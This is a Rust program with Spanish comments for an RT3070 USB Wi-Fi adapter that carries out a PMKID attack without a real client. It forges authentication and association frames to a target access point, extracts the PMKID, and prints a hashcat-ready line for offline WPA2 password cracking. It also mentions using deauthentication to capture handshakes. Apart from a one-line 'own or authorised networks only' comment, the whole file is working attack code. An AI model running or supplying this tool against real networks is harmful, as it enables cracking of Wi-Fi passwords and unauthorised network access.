// E0-25: provocar un PMKID sin cliente real. Envia por USB crudo (RT3070)
// Authentication Request (open) + Association Request con RSN IE (WPA2-PSK,
// PMKID count=1 en cero + Supported Rates). Si el AP responde (Auth/Assoc
// Response y/o EAPOL M1), lo escucha en EP 0x81 y saca el PMKID:
//   - RSN IE (PMKID count + 16B) del (Re)Association Response
//   - KDE PMKID (00-0F-AC-04) dentro del EAPOL Key M1 (AP→STA)
// y emite una linea hashcat `WPA*01*PMKID*MACAP*MACSTA*ESSID_HEX***`.
// Layout TX = el MEDIDO en deauth.rs (FIX 2026-11-28): TXWI+802.11+pad, SIN +4
// de TXINFO en PKT_LEN + USB end-pad 4B + DMA saneo + MCU 0x111c/0x3e04.
// Uso: rt3070_assoc <SSID> <BSSID> <canal> [MAC propia] [listen_ms]
// Solo redes propias/autorizadas.
mod common;
use common::*;
use std::process::exit;
use std::time::{Duration, Instant};

const EP_TX: u8 = 0x01;
const EP_RX: u8 = 0x81;

fn parse_mac(s: &str) -> [u8; 6] {
    let p: Vec<u8> = s.split([':', '-']).filter_map(|x| u8::from_str_radix(x, 16).ok()).collect();
    if p.len() != 6 { eprintln!("MAC invalida: {s}"); exit(2); }
    [p[0], p[1], p[2], p[3], p[4], p[5]]
}

fn mac_hex(m: &[u8; 6]) -> String { m.iter().map(|x| format!("{x:02x}")).collect::<Vec<_>>().join("") }

fn mgmt(fc: u16, da: &[u8; 6], sa: &[u8; 6], bssid: &[u8; 6], body: &[u8]) -> Vec<u8> {
    let mut f = Vec::new();
    f.extend_from_slice(&fc.to_le_bytes());
    f.extend_from_slice(&[0, 0]);          // duration
    f.extend_from_slice(da);
    f.extend_from_slice(sa);
    f.extend_from_slice(bssid);
    f.extend_from_slice(&[0, 0]);          // sequence control
    f.extend_from_slice(body);
    f
}

fn rsn_ie_wpa2_psk() -> Vec<u8> {
    let mut r = Vec::new();
    r.extend_from_slice(&1u16.to_le_bytes());            // version
    r.extend_from_slice(&[0x00, 0x0f, 0xac, 0x04]);      // group cipher AES
    r.extend_from_slice(&1u16.to_le_bytes());            // pairwise count
    r.extend_from_slice(&[0x00, 0x0f, 0xac, 0x04]);      // pairwise AES
    r.extend_from_slice(&1u16.to_le_bytes());            // AKM count
    r.extend_from_slice(&[0x00, 0x0f, 0xac, 0x02]);      // AKM PSK
    r.extend_from_slice(&0u16.to_le_bytes());            // RSN capabilities
    r.extend_from_slice(&1u16.to_le_bytes());            // PMKID count
    r.extend_from_slice(&[0u8; 16]);                     // PMKID vacio
    let mut ie = vec![48, r.len() as u8];
    ie.extend_from_slice(&r);
    ie
}

fn supported_rates_ie() -> Vec<u8> {
    // 1,2,5.5,11 (basic) + 6,9,12,18,24,36,48,54 — un cliente real los manda.
    let mut ie = vec![1u8, 4, 0x82, 0x84, 0x8b, 0x96];
    ie.extend_from_slice(&[50u8, 8, 0x0c, 0x12, 0x18, 0x24, 0x30, 0x48, 0x60, 0x6c]);
    ie
}

/// Envia una trama de gestion UNICAST con el layout TX medido (deauth.rs).
fn send(h: &rusb::DeviceHandle<rusb::Context>, frame: &[u8], ack: bool) -> bool {
    let txwi = txwi_bytes(frame.len() as u16, ack, 1);
    let mut payload = Vec::new();
    payload.extend_from_slice(&txwi);
    payload.extend_from_slice(frame);
    while payload.len() % 4 != 0 { payload.push(0); }       // L2/802.11 pad
    let total = payload.len() as u16;                        // PKT_LEN sin TXINFO
    let info_w0: u32 = (total as u32) | (1 << 24) | (2 << 25); // WIV=1, QSEL=2
    let mut out = Vec::new();
    out.extend_from_slice(&info_w0.to_le_bytes());
    out.extend_from_slice(&payload);
    out.extend_from_slice(&[0u8; 4]);                        // USB end-pad

    // Saneo TX DMA + TX/RX enable + RF vivo + MCU medido (igual que deauth.rs).
    let cur = reg_read(h, USB_DMA_CFG).unwrap_or(0);
    let _ = reg_write(h, USB_DMA_CFG, (cur | 0x0008_0000 | 0x0001_0000) & !0x8000_0000);
    std::thread::sleep(Duration::from_millis(10));
    let _ = reg_write(h, USB_DMA_CFG, USB_DMA_CFG_SANO);
    std::thread::sleep(Duration::from_millis(10));
    let _ = reg_write(h, MAC_SYS_CTRL, 0x0000_000c);         // TX_EN | RX_EN
    let _ = rfcsr_write(h, 1, RFCSR1_VIVO);
    let _ = reg_write16(h, MCU_CMD_REG, MCU_CMD_ENABLE); let _ = reg_write16(h, MCU_KICK_REG, MCU_KICK);
    let _ = reg_write16(h, MCU_CMD_REG, MCU_CMD_MODE); let _ = reg_write16(h, MCU_KICK_REG, MCU_KICK);
    let _ = reg_write16(h, MCU_CMD_REG, MCU_CMD_ENABLE); let _ = reg_write16(h, MCU_KICK_REG, MCU_KICK);

    let ok = match h.write_bulk(EP_TX, &out, Duration::from_millis(1000)) {
        Ok(_) => true,
        Err(e) => { println!("  bulk EP0x01 ERR: {e:?}"); false }
    };
    for l in drain_tx_status(h, 4) { println!("  [status] {l}"); }
    ok
}

/// Escucha EP 0x81 `ms` ms y devuelve frames 802.11 completos (sin FCS).
fn listen(h: &rusb::DeviceHandle<rusb::Context>, ms: u64) -> Vec<Vec<u8>> {
    let _ = h.clear_halt(EP_RX);
    let deadline = Instant::now() + Duration::from_millis(ms);
    let mut buf = vec![0u8; 8192];
    let mut out: Vec<Vec<u8>> = Vec::new();
    while Instant::now() < deadline {
        match h.read_bulk(EP_RX, &mut buf, Duration::from_millis(200)) {
            Ok(n) if n >= 4 => {
                for f in walk_rx(&buf[..n]) {
                    let keep = f.data.len().saturating_sub(4); // sin FCS
                    if keep >= 24 { out.push(f.data[..keep].to_vec()); }
                }
            }
            Ok(_) => {}
            Err(rusb::Error::Timeout) => {}
            Err(rusb::Error::Pipe) => { let _ = h.clear_halt(EP_RX); std::thread::sleep(Duration::from_millis(20)); }
            Err(_) => { std::thread::sleep(Duration::from_millis(20)); }
        }
    }
    out
}

fn fc_of(w: &[u8]) -> (u8, u8, bool, bool) {
    let fc = u16::from_le_bytes([w[0], w[1]]);
    (((fc >> 2) & 3) as u8, ((fc >> 4) & 15) as u8, (fc >> 8) & 1 == 1, (fc >> 9) & 1 == 1)
}

/// PMKID del RSN IE (id=48) de un (Re)Association Response. Bounds-checked.
fn pmkid_from_rsn(rsn: &[u8]) -> Option<[u8; 16]> {
    let mut i = 2usize; // version
    if rsn.len() < i + 4 { return None; }
    i += 4; // group cipher
    if rsn.len() < i + 2 { return None; }
    let np = u16::from_le_bytes([rsn[i], rsn[i + 1]]) as usize; i += 2;
    i = i.checked_add(4 * np)?;
    if rsn.len() < i + 2 { return None; }
    let na = u16::from_le_bytes([rsn[i], rsn[i + 1]]) as usize; i += 2;
    i = i.checked_add(4 * na)?;
    if rsn.len() < i + 2 { return None; }
    i += 2; // RSN capabilities
    if rsn.len() < i + 2 { return None; }
    let nk = u16::from_le_bytes([rsn[i], rsn[i + 1]]) as usize; i += 2;
    if nk == 0 { return None; }
    if rsn.len() < i + 16 { return None; }
    let mut p = [0u8; 16]; p.copy_from_slice(&rsn[i..i + 16]); Some(p)
}

fn rsn_ie_of(body: &[u8]) -> Option<&[u8]> {
    let mut i = 0usize;
    while i + 2 <= body.len() {
        let id = body[i]; let l = body[i + 1] as usize;
        if i + 2 + l > body.len() { return None; }
        if id == 48 { return Some(&body[i + 2..i + 2 + l]); }
        i += 2 + l;
    }
    None
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    let ssid = a.get(1).cloned().unwrap_or_default();
    let bssid = parse_mac(a.get(2).map(|s| s.as_str()).unwrap_or("00:00:00:00:00:00"));
    let chan: u8 = a.get(3).and_then(|s| s.parse().ok()).unwrap_or(11);
    let sta = parse_mac(a.get(4).map(|s| s.as_str()).unwrap_or("DE:AD:BE:EF:13:37"));
    let listen_ms: u64 = a.get(5).and_then(|s| s.parse().ok()).unwrap_or(1500);
    if ssid.is_empty() { eprintln!("Uso: rt3070_assoc <SSID> <BSSID> <canal> [MAC propia] [listen_ms]"); exit(2); }

    let h = match open_rt3070() { Ok(h) => h, Err(e) => { eprintln!("open: {e:?}"); exit(1); } };
    let dw0 = u32::from_le_bytes(sta[0..4].try_into().unwrap());
    let dw1 = (sta[4] as u32) | ((sta[5] as u32) << 8);
    let _ = reg_write(&h, MAC_ADDR_DW0, dw0);
    let _ = reg_write(&h, MAC_ADDR_DW1, dw1);
    // BUG FIX 2026-11-28: los registros BSSID deben contener la MAC del AP,
    // no la propia (antes se copiaba dw0/dw1 → el AP no reconocía la_assoc).
    let bw0 = u32::from_le_bytes(bssid[0..4].try_into().unwrap());
    let bw1 = (bssid[4] as u32) | ((bssid[5] as u32) << 8);
    let _ = reg_write(&h, MAC_BSSID_DW0, bw0);
    let _ = reg_write(&h, MAC_BSSID_DW1, bw1);
    if let Err(e) = config_channel_rt3070(&h, chan) { eprintln!("canal: {e:?}"); }
    let _ = enable_tx_pa(&h);
    let _ = reg_write(&h, USB_DMA_CFG, USB_DMA_CFG_SANO);
    let _ = reg_write(&h, MAC_SYS_CTRL, 0x0000_000c);   // TX_EN | RX_EN
    let _ = rx_filter_monitor(&h);                      // capturar respuestas del AP
    let _ = h.clear_halt(EP_RX);
    std::thread::sleep(Duration::from_millis(20));

    let ap_hex = mac_hex(&bssid);
    let sta_hex = mac_hex(&sta);
    let ssid_hex: String = ssid.as_bytes().iter().map(|b| format!("{b:02x}")).collect();
    let mut pmkid_found: Option<[u8; 16]> = None;

    let emit = |pmkid: &[u8; 16], tag: &str| {
        let h: String = pmkid.iter().map(|x| format!("{x:02x}")).collect();
        println!("PMKID[{tag}]={h}");
        println!("WPA*01*{h}*{ap_hex}*{sta_hex}*{ssid_hex}***");
    };

    // Authentication Request: algorithm=Open(0), transaction=1, status=0
    let auth = mgmt(0x00b0, &bssid, &sta, &bssid, &[0, 0, 1, 0, 0, 0]);
    println!("Auth Request {} bytes", auth.len());
    let _ = send(&h, &auth, false);
    let auth_rx = listen(&h, 600);
    let mut auth_ok = false;
    for w in &auth_rx {
        let (ft, sub, _tds, fds) = fc_of(w);
        if ft == 0 && sub == 11 && fds && w[10..16] == bssid && w.len() >= 30 {
            let seq = u16::from_le_bytes([w[24 + 2], w[24 + 3]]);
            let status = u16::from_le_bytes([w[24 + 4], w[24 + 5]]);
            println!("Auth Response seq={seq} status={status}");
            if seq == 2 && status == 0 { auth_ok = true; }
        }
    }
    println!("auth_ok={auth_ok} (frames_escuchados={})", auth_rx.len());
    {
        let mut mgmt_seen: Vec<(u8, u8, u8, u8)> = Vec::new();
        for w in &auth_rx { let (t, s, _, _) = fc_of(w); if t == 0 { mgmt_seen.push((t, s, w[10], w[11])); } }
        println!("  mgmt durante auth: {mgmt_seen:?}");
    }

    // Association Request: capability ESS+Privacy, listen 10, SSID + rates + RSN
    let mut body = vec![0x01, 0x04, 0x0a, 0x00];
    body.push(0); body.push(ssid.len() as u8); body.extend_from_slice(ssid.as_bytes());
    body.extend_from_slice(&supported_rates_ie());
    body.extend_from_slice(&rsn_ie_wpa2_psk());
    let assoc = mgmt(0x0000, &bssid, &sta, &bssid, &body);
    println!("Assoc Request {} bytes (SSID={ssid})", assoc.len());
    let ok = send(&h, &assoc, false);
    println!("{}", if ok { "Assoc Request enviada (TXDONE arriba)" } else { "Fallo al enviar Assoc Request" });

    let rx = listen(&h, listen_ms);
    let mut assoc_ok = false;
    let mut m1_seen = false;
    for w in &rx {
        let (ft, sub, _tds, fds) = fc_of(w);
        // (Re)Association Response del AP
        if ft == 0 && (sub == 1 || sub == 3) && fds && w[10..16] == bssid && w.len() >= 28 {
            let status = u16::from_le_bytes([w[24], w[25]]);
            println!("Assoc Response sub={sub} status={status}");
            if status == 0 { assoc_ok = true; }
            let blen = w.len();
            let body = &w[24..blen];
            // cuerpo assoc resp: capability(2)+status(2)+aid(2)+IEs...
            if body.len() >= 6 {
                if let Some(rsn) = rsn_ie_of(&body[6..]) {
                    if let Some(pmkid) = pmkid_from_rsn(rsn) {
                        pmkid_found = Some(pmkid);
                        emit(&pmkid, "assoc-response-RSN");
                    }
                }
            }
        }
        // EAPOL Key M1 (AP→STA, type data) con KDE PMKID 00-0F-AC-04
        if ft == 2 {
            // buscar KDE PMKID: DD 14 00 0F AC 04 <16>
            let mut i = 0usize;
            while i + 22 <= w.len() {
                if w[i] == 0xdd && w[i + 1] == 0x14 && w[i + 2] == 0x00 && w[i + 3] == 0x0f && w[i + 4] == 0xac && w[i + 5] == 0x04 {
                    let mut p = [0u8; 16]; p.copy_from_slice(&w[i + 6..i + 22]);
                    // PMKID de ceros no sirve para crackear
                    if p.iter().any(|x| *x != 0) {
                        m1_seen = true;
                        pmkid_found = Some(p);
                        emit(&p, "EAPOL-M1-KDE");
                    }
                    break;
                }
                i += 1;
            }
            // ethertype 0x888e → EAPOL M1
            if w.windows(2).any(|x| x == [0x88, 0x8e]) { m1_seen = true; }
        }
    }

    println!("--- veredicto ---");
    println!("assoc_ok={assoc_ok} m1_seen={m1_seen} pmkid={}", pmkid_found.map(|_| "SI".to_string()).unwrap_or_else(|| "no".into()));
    println!("frames_escuchados_tras_assoc={}", rx.len());
    if pmkid_found.is_none() {
        eprintln!("Sin PMKID (el AP lo suprime o no responde). Capturar handshake real con un cliente asociado + deauth.");
    }
}
